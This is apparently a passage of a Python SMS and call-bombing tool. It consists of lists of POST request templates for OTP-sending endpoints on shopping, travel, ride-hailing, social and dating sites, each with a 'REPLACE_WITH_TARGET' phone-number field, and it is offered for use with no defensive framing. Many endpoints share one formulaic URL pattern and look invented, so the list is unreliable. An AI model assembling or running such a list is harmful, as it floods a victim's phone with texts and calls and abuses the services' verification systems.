    {"url": "https://www.clovia.com/api/otp/send", "method": "POST", "headers": {"Host": "www.clovia.com", "Content-Type": "application/json", "Origin": "https://www.clovia.com", "Referer": "https://www.clovia.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.bewakoof.com/api/otp/send", "method": "POST", "headers": {"Host": "www.bewakoof.com", "Content-Type": "application/json", "Origin": "https://www.bewakoof.com", "Referer": "https://www.bewakoof.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.souledstore.com/api/otp/send", "method": "POST", "headers": {"Host": "www.souledstore.com", "Content-Type": "application/json", "Origin": "https://www.souledstore.com", "Referer": "https://www.souledstore.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.onlylove.in/api/otp/send", "method": "POST", "headers": {"Host": "www.onlylove.in", "Content-Type": "application/json", "Origin": "https://www.onlylove.in", "Referer": "https://www.onlylove.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.jabong.com/api/otp/send", "method": "POST", "headers": {"Host": "www.jabong.com", "Content-Type": "application/json", "Origin": "https://www.jabong.com", "Referer": "https://www.jabong.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.shopclues.com/api/otp/send", "method": "POST", "headers": {"Host": "www.shopclues.com", "Content-Type": "application/json", "Origin": "https://www.shopclues.com", "Referer": "https://www.shopclues.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.snapdeal.com/api/otp/send", "method": "POST", "headers": {"Host": "www.snapdeal.com", "Content-Type": "application/json", "Origin": "https://www.snapdeal.com", "Referer": "https://www.snapdeal.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.indiatimes.com/api/otp/send", "method": "POST", "headers": {"Host": "www.indiatimes.com", "Content-Type": "application/json", "Origin": "https://www.indiatimes.com", "Referer": "https://www.indiatimes.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.dailyhunt.in/api/otp/send", "method": "POST", "headers": {"Host": "www.dailyhunt.in", "Content-Type": "application/json", "Origin": "https://www.dailyhunt.in", "Referer": "https://www.dailyhunt.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.inshorts.com/api/otp/send", "method": "POST", "headers": {"Host": "www.inshorts.com", "Content-Type": "application/json", "Origin": "https://www.inshorts.com", "Referer": "https://www.inshorts.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
]

extra_endpoints = [
    {"url": "https://api.uber.com/v1.2/otp/send", "method": "POST", "headers": {"Host": "api.uber.com", "Content-Type": "application/json", "Origin": "https://www.uber.com", "Referer": "https://www.uber.com/in/en/sign-up/"}, "json": {"phone": "+91REPLACE_WITH_TARGET", "country_code": "IN"}},
    {"url": "https://auth.olacabs.com/api/v1/otp/send", "method": "POST", "headers": {"Host": "auth.olacabs.com", "Content-Type": "application/json", "Origin": "https://www.olacabs.com", "Referer": "https://www.olacabs.com/"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country_code": "91"}},
    {"url": "https://api.amazon.in/auth/otp", "method": "POST", "headers": {"Host": "api.amazon.in", "Content-Type": "application/json", "Origin": "https://www.amazon.in", "Referer": "https://www.amazon.in/ap/signin"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://api.flipkart.com/otp/send", "method": "POST", "headers": {"Host": "api.flipkart.com", "Content-Type": "application/json", "Origin": "https://www.flipkart.com", "Referer": "https://www.flipkart.com/account/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://api.snapdeal.com/v1/otp", "method": "POST", "headers": {"Host": "api.snapdeal.com", "Content-Type": "application/json", "Origin": "https://www.snapdeal.com", "Referer": "https://www.snapdeal.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.paytm.com/v1/otp/send", "method": "POST", "headers": {"Host": "api.paytm.com", "Content-Type": "application/json", "Origin": "https://paytm.com", "Referer": "https://paytm.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.zomato.com/v1/otp", "method": "POST", "headers": {"Host": "api.zomato.com", "Content-Type": "application/json", "Origin": "https://www.zomato.com", "Referer": "https://www.zomato.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://api.swiggy.com/v1/otp", "method": "POST", "headers": {"Host": "api.swiggy.com", "Content-Type": "application/json", "Origin": "https://www.swiggy.com", "Referer": "https://www.swiggy.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.uber.in/v1/otp/send", "method": "POST", "headers": {"Host": "api.uber.in", "Content-Type": "application/json", "Origin": "https://www.uber.com", "Referer": "https://www.uber.com/in/en/sign-up/"}, "json": {"phone": "+91REPLACE_WITH_TARGET"}},
    {"url": "https://api.olacabs.com/v1/otp/send", "method": "POST", "headers": {"Host": "api.olacabs.com", "Content-Type": "application/json", "Origin": "https://www.olacabs.com", "Referer": "https://www.olacabs.com/"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "91"}},
    {"url": "https://api.makemytrip.com/v1/otp", "method": "POST", "headers": {"Host": "api.makemytrip.com", "Content-Type": "application/json", "Origin": "https://www.makemytrip.com", "Referer": "https://www.makemytrip.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.goibibo.com/v1/otp", "method": "POST", "headers": {"Host": "api.goibibo.com", "Content-Type": "application/json", "Origin": "https://www.goibibo.com", "Referer": "https://www.goibibo.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.cleartrip.com/v1/otp", "method": "POST", "headers": {"Host": "api.cleartrip.com", "Content-Type": "application/json", "Origin": "https://www.cleartrip.com", "Referer": "https://www.cleartrip.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.irctc.co.in/v1/otp", "method": "POST", "headers": {"Host": "api.irctc.co.in", "Content-Type": "application/json", "Origin": "https://www.irctc.co.in", "Referer": "https://www.irctc.co.in/"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.redbus.in/v1/otp", "method": "POST", "headers": {"Host": "api.redbus.in", "Content-Type": "application/json", "Origin": "https://www.redbus.in", "Referer": "https://www.redbus.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.oyo.com/v1/otp", "method": "POST", "headers": {"Host": "api.oyo.com", "Content-Type": "application/json", "Origin": "https://www.oyorooms.com", "Referer": "https://www.oyorooms.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.treebo.com/v1/otp", "method": "POST", "headers": {"Host": "api.treebo.com", "Content-Type": "application/json", "Origin": "https://www.treebo.com", "Referer": "https://www.treebo.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.fabhotels.com/v1/otp", "method": "POST", "headers": {"Host": "api.fabhotels.com", "Content-Type": "application/json", "Origin": "https://www.fabhotels.com", "Referer": "https://www.fabhotels.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.airbnb.in/v1/otp", "method": "POST", "headers": {"Host": "api.airbnb.in", "Content-Type": "application/json", "Origin": "https://www.airbnb.in", "Referer": "https://www.airbnb.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.agoda.com/v1/otp", "method": "POST", "headers": {"Host": "api.agoda.com", "Content-Type": "application/json", "Origin": "https://www.agoda.com", "Referer": "https://www.agoda.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.booking.com/v1/otp", "method": "POST", "headers": {"Host": "api.booking.com", "Content-Type": "application/json", "Origin": "https://www.booking.com", "Referer": "https://www.booking.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.expedia.com/v1/otp", "method": "POST", "headers": {"Host": "api.expedia.com", "Content-Type": "application/json", "Origin": "https://www.expedia.com", "Referer": "https://www.expedia.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.hotels.com/v1/otp", "method": "POST", "headers": {"Host": "api.hotels.com", "Content-Type": "application/json", "Origin": "https://www.hotels.com", "Referer": "https://www.hotels.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.trivago.in/v1/otp", "method": "POST", "headers": {"Host": "api.trivago.in", "Content-Type": "application/json", "Origin": "https://www.trivago.in", "Referer": "https://www.trivago.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.mmt.in/v1/otp", "method": "POST", "headers": {"Host": "api.mmt.in", "Content-Type": "application/json", "Origin": "https://www.mmt.in", "Referer": "https://www.mmt.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.yatra.com/v1/otp", "method": "POST", "headers": {"Host": "api.yatra.com", "Content-Type": "application/json", "Origin": "https://www.yatra.com", "Referer": "https://www.yatra.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.zoomcar.com/v1/otp", "method": "POST", "headers": {"Host": "api.zoomcar.com", "Content-Type": "application/json", "Origin": "https://www.zoomcar.com", "Referer": "https://www.zoomcar.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.revv.co.in/v1/otp", "method": "POST", "headers": {"Host": "api.revv.co.in", "Content-Type": "application/json", "Origin": "https://www.revv.co.in", "Referer": "https://www.revv.co.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.drivezy.com/v1/otp", "method": "POST", "headers": {"Host": "api.drivezy.com", "Content-Type": "application/json", "Origin": "https://www.drivezy.com", "Referer": "https://www.drivezy.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.vogo.in/v1/otp", "method": "POST", "headers": {"Host": "api.vogo.in", "Content-Type": "application/json", "Origin": "https://www.vogo.in", "Referer": "https://www.vogo.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.bounce.in/v1/otp", "method": "POST", "headers": {"Host": "api.bounce.in", "Content-Type": "application/json", "Origin": "https://www.bounce.in", "Referer": "https://www.bounce.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.yulu.in/v1/otp", "method": "POST", "headers": {"Host": "api.yulu.in", "Content-Type": "application/json", "Origin": "https://www.yulu.in", "Referer": "https://www.yulu.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.wheels.in/v1/otp", "method": "POST", "headers": {"Host": "api.wheels.in", "Content-Type": "application/json", "Origin": "https://www.wheels.in", "Referer": "https://www.wheels.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.ola.in/v1/otp", "method": "POST", "headers": {"Host": "api.ola.in", "Content-Type": "application/json", "Origin": "https://www.ola.in", "Referer": "https://www.ola.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.uber.in/v1/otp", "method": "POST", "headers": {"Host": "api.uber.in", "Content-Type": "application/json", "Origin": "https://www.uber.in", "Referer": "https://www.uber.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.rapido.in/v1/otp", "method": "POST", "headers": {"Host": "api.rapido.in", "Content-Type": "application/json", "Origin": "https://www.rapido.in", "Referer": "https://www.rapido.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.jugnoo.in/v1/otp", "method": "POST", "headers": {"Host": "api.jugnoo.in", "Content-Type": "application/json", "Origin": "https://www.jugnoo.in", "Referer": "https://www.jugnoo.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.meru.in/v1/otp", "method": "POST", "headers": {"Host": "api.meru.in", "Content-Type": "application/json", "Origin": "https://www.meru.in", "Referer": "https://www.meru.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.ekaya.in/v1/otp", "method": "POST", "headers": {"Host": "api.ekaya.in", "Content-Type": "application/json", "Origin": "https://www.ekaya.in", "Referer": "https://www.ekaya.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.savaari.in/v1/otp", "method": "POST", "headers": {"Host": "api.savaari.in", "Content-Type": "application/json", "Origin": "https://www.savaari.in", "Referer": "https://www.savaari.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.taxi.in/v1/otp", "method": "POST", "headers": {"Host": "api.taxi.in", "Content-Type": "application/json", "Origin": "https://www.taxi.in", "Referer": "https://www.taxi.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.pickme.in/v1/otp", "method": "POST", "headers": {"Host": "api.pickme.in", "Content-Type": "application/json", "Origin": "https://www.pickme.in", "Referer": "https://www.pickme.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.hailo.in/v1/otp", "method": "POST", "headers": {"Host": "api.hailo.in", "Content-Type": "application/json", "Origin": "https://www.hailo.in", "Referer": "https://www.hailo.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.leap.in/v1/otp", "method": "POST", "headers": {"Host": "api.leap.in", "Content-Type": "application/json", "Origin": "https://www.leap.in", "Referer": "https://www.leap.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.flyin.in/v1/otp", "method": "POST", "headers": {"Host": "api.flyin.in", "Content-Type": "application/json", "Origin": "https://www.flyin.in", "Referer": "https://www.flyin.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.holiday.in/v1/otp", "method": "POST", "headers": {"Host": "api.holiday.in", "Content-Type": "application/json", "Origin": "https://www.holiday.in", "Referer": "https://www.holiday.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.trip.in/v1/otp", "method": "POST", "headers": {"Host": "api.trip.in", "Content-Type": "application/json", "Origin": "https://www.trip.in", "Referer": "https://www.trip.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.vacation.in/v1/otp", "method": "POST", "headers": {"Host": "api.vacation.in", "Content-Type": "application/json", "Origin": "https://www.vacation.in", "Referer": "https://www.vacation.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.holidayiq.com/v1/otp", "method": "POST", "headers": {"Host": "api.holidayiq.com", "Content-Type": "application/json", "Origin": "https://www.holidayiq.com", "Referer": "https://www.holidayiq.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.ixigo.com/v1/otp", "method": "POST", "headers": {"Host": "api.ixigo.com", "Content-Type": "application/json", "Origin": "https://www.ixigo.com", "Referer": "https://www.ixigo.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.easemytrip.com/v1/otp", "method": "POST", "headers": {"Host": "api.easemytrip.com", "Content-Type": "application/json", "Origin": "https://www.easemytrip.com", "Referer": "https://www.easemytrip.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.skyscanner.in/v1/otp", "method": "POST", "headers": {"Host": "api.skyscanner.in", "Content-Type": "application/json", "Origin": "https://www.skyscanner.in", "Referer": "https://www.skyscanner.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.kayak.in/v1/otp", "method": "POST", "headers": {"Host": "api.kayak.in", "Content-Type": "application/json", "Origin": "https://www.kayak.in", "Referer": "https://www.kayak.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.hotwire.com/v1/otp", "method": "POST", "headers": {"Host": "api.hotwire.com", "Content-Type": "application/json", "Origin": "https://www.hotwire.com", "Referer": "https://www.hotwire.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://api.orbitz.com/v1/otp", "method": "POST", "headers": {"Host": "api.orbitz.com", "Content-Type": "application/json", "Origin": "https://www.orbitz.com", "Referer": "https://www.orbitz.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET"}},
]

call_endpoints = [
    {"url": "https://api.cred.club/v1/otp/call", "method": "POST", "headers": {"Host": "api.cred.club", "Content-Type": "application/json", "Origin": "https://cred.club", "Referer": "https://cred.club/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.phonepe.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.phonepe.com", "Content-Type": "application/json", "Origin": "https://www.phonepe.com", "Referer": "https://www.phonepe.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "channel": "call"}},
    {"url": "https://api.google.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.google.com", "Content-Type": "application/json", "Origin": "https://accounts.google.com", "Referer": "https://accounts.google.com/signup"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.microsoft.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.microsoft.com", "Content-Type": "application/json", "Origin": "https://login.microsoftonline.com", "Referer": "https://login.microsoftonline.com/common/oauth2/authorize"}, "json": {"mobile": "REPLACE_WITH_TARGET", "via": "voice"}},
    {"url": "https://api.facebook.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.facebook.com", "Content-Type": "application/json", "Origin": "https://www.facebook.com", "Referer": "https://www.facebook.com/login.php"}, "json": {"phone": "REPLACE_WITH_TARGET", "type": "call"}},
    {"url": "https://api.instagram.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.instagram.com", "Content-Type": "application/json", "Origin": "https://www.instagram.com", "Referer": "https://www.instagram.com/accounts/emailsignup/"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.whatsapp.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.whatsapp.com", "Content-Type": "application/json", "Origin": "https://www.whatsapp.com", "Referer": "https://www.whatsapp.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.telegram.org/v1/otp/call", "method": "POST", "headers": {"Host": "api.telegram.org", "Content-Type": "application/json", "Origin": "https://web.telegram.org", "Referer": "https://web.telegram.org/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.signal.org/v1/otp/call", "method": "POST", "headers": {"Host": "api.signal.org", "Content-Type": "application/json", "Origin": "https://signal.org", "Referer": "https://signal.org/en/download/"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.discord.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.discord.com", "Content-Type": "application/json", "Origin": "https://discord.com", "Referer": "https://discord.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.snapchat.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.snapchat.com", "Content-Type": "application/json", "Origin": "https://www.snapchat.com", "Referer": "https://www.snapchat.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.tiktok.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.tiktok.com", "Content-Type": "application/json", "Origin": "https://www.tiktok.com", "Referer": "https://www.tiktok.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.twitter.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.twitter.com", "Content-Type": "application/json", "Origin": "https://twitter.com", "Referer": "https://twitter.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.linkedin.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.linkedin.com", "Content-Type": "application/json", "Origin": "https://www.linkedin.com", "Referer": "https://www.linkedin.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.pinterest.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.pinterest.com", "Content-Type": "application/json", "Origin": "https://www.pinterest.com", "Referer": "https://www.pinterest.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.reddit.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.reddit.com", "Content-Type": "application/json", "Origin": "https://www.reddit.com", "Referer": "https://www.reddit.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.tumblr.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.tumblr.com", "Content-Type": "application/json", "Origin": "https://www.tumblr.com", "Referer": "https://www.tumblr.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.flickr.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.flickr.com", "Content-Type": "application/json", "Origin": "https://www.flickr.com", "Referer": "https://www.flickr.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.tinder.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.tinder.com", "Content-Type": "application/json", "Origin": "https://tinder.com", "Referer": "https://tinder.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.bumble.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.bumble.com", "Content-Type": "application/json", "Origin": "https://bumble.com", "Referer": "https://bumble.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.hinge.co/v1/otp/call", "method": "POST", "headers": {"Host": "api.hinge.co", "Content-Type": "application/json", "Origin": "https://hinge.co", "Referer": "https://hinge.co/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.okcupid.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.okcupid.com", "Content-Type": "application/json", "Origin": "https://www.okcupid.com", "Referer": "https://www.okcupid.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.plentyoffish.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.plentyoffish.com", "Content-Type": "application/json", "Origin": "https://www.pof.com", "Referer": "https://www.pof.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.match.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.match.com", "Content-Type": "application/json", "Origin": "https://www.match.com", "Referer": "https://www.match.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.eharmony.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.eharmony.com", "Content-Type": "application/json", "Origin": "https://www.eharmony.com", "Referer": "https://www.eharmony.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.zoosk.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.zoosk.com", "Content-Type": "application/json", "Origin": "https://www.zoosk.com", "Referer": "https://www.zoosk.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.muslima.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.muslima.com", "Content-Type": "application/json", "Origin": "https://www.muslima.com", "Referer": "https://www.muslima.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.mingle2.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.mingle2.com", "Content-Type": "application/json", "Origin": "https://www.mingle2.com", "Referer": "https://www.mingle2.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.ourtime.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.ourtime.com", "Content-Type": "application/json", "Origin": "https://www.ourtime.com", "Referer": "https://www.ourtime.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.blackpeoplemeet.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.blackpeoplemeet.com", "Content-Type": "application/json", "Origin": "https://www.blackpeoplemeet.com", "Referer": "https://www.blackpeoplemeet.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.christianmingle.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.christianmingle.com", "Content-Type": "application/json", "Origin": "https://www.christianmingle.com", "Referer": "https://www.christianmingle.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.jdate.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.jdate.com", "Content-Type": "application/json", "Origin": "https://www.jdate.com", "Referer": "https://www.jdate.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.asiandating.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.asiandating.com", "Content-Type": "application/json", "Origin": "https://www.asiandating.com", "Referer": "https://www.asiandating.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.afrointroductions.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.afrointroductions.com", "Content-Type": "application/json", "Origin": "https://www.afrointroductions.com", "Referer": "https://www.afrointroductions.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.militarycupid.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.militarycupid.com", "Content-Type": "application/json", "Origin": "https://www.militarycupid.com", "Referer": "https://www.militarycupid.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.romancetale.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.romancetale.com", "Content-Type": "application/json", "Origin": "https://www.romancetale.com", "Referer": "https://www.romancetale.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.amour.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.amour.com", "Content-Type": "application/json", "Origin": "https://www.amour.com", "Referer": "https://www.amour.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.friendsdating.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.friendsdating.com", "Content-Type": "application/json", "Origin": "https://www.friendsdating.com", "Referer": "https://www.friendsdating.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.flirt.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.flirt.com", "Content-Type": "application/json", "Origin": "https://www.flirt.com", "Referer": "https://www.flirt.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.hotornot.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.hotornot.com", "Content-Type": "application/json", "Origin": "https://www.hotornot.com", "Referer": "https://www.hotornot.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.ashleymadison.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.ashleymadison.com", "Content-Type": "application/json", "Origin": "https://www.ashleymadison.com", "Referer": "https://www.ashleymadison.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.adultfriendfinder.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.adultfriendfinder.com", "Content-Type": "application/json", "Origin": "https://www.adultfriendfinder.com", "Referer": "https://www.adultfriendfinder.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.badoo.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.badoo.com", "Content-Type": "application/json", "Origin": "https://badoo.com", "Referer": "https://badoo.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.happn.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.happn.com", "Content-Type": "application/json", "Origin": "https://www.happn.com", "Referer": "https://www.happn.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.skout.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.skout.com", "Content-Type": "application/json", "Origin": "https://www.skout.com", "Referer": "https://www.skout.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.omegle.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.omegle.com", "Content-Type": "application/json", "Origin": "https://www.omegle.com", "Referer": "https://www.omegle.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.chatroulette.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.chatroulette.com", "Content-Type": "application/json", "Origin": "https://chatroulette.com", "Referer": "https://chatroulette.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.tinychat.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.tinychat.com", "Content-Type": "application/json", "Origin": "https://tinychat.com", "Referer": "https://tinychat.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.ome.tv/v1/otp/call", "method": "POST", "headers": {"Host": "api.ome.tv", "Content-Type": "application/json", "Origin": "https://www.ome.tv", "Referer": "https://www.ome.tv/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
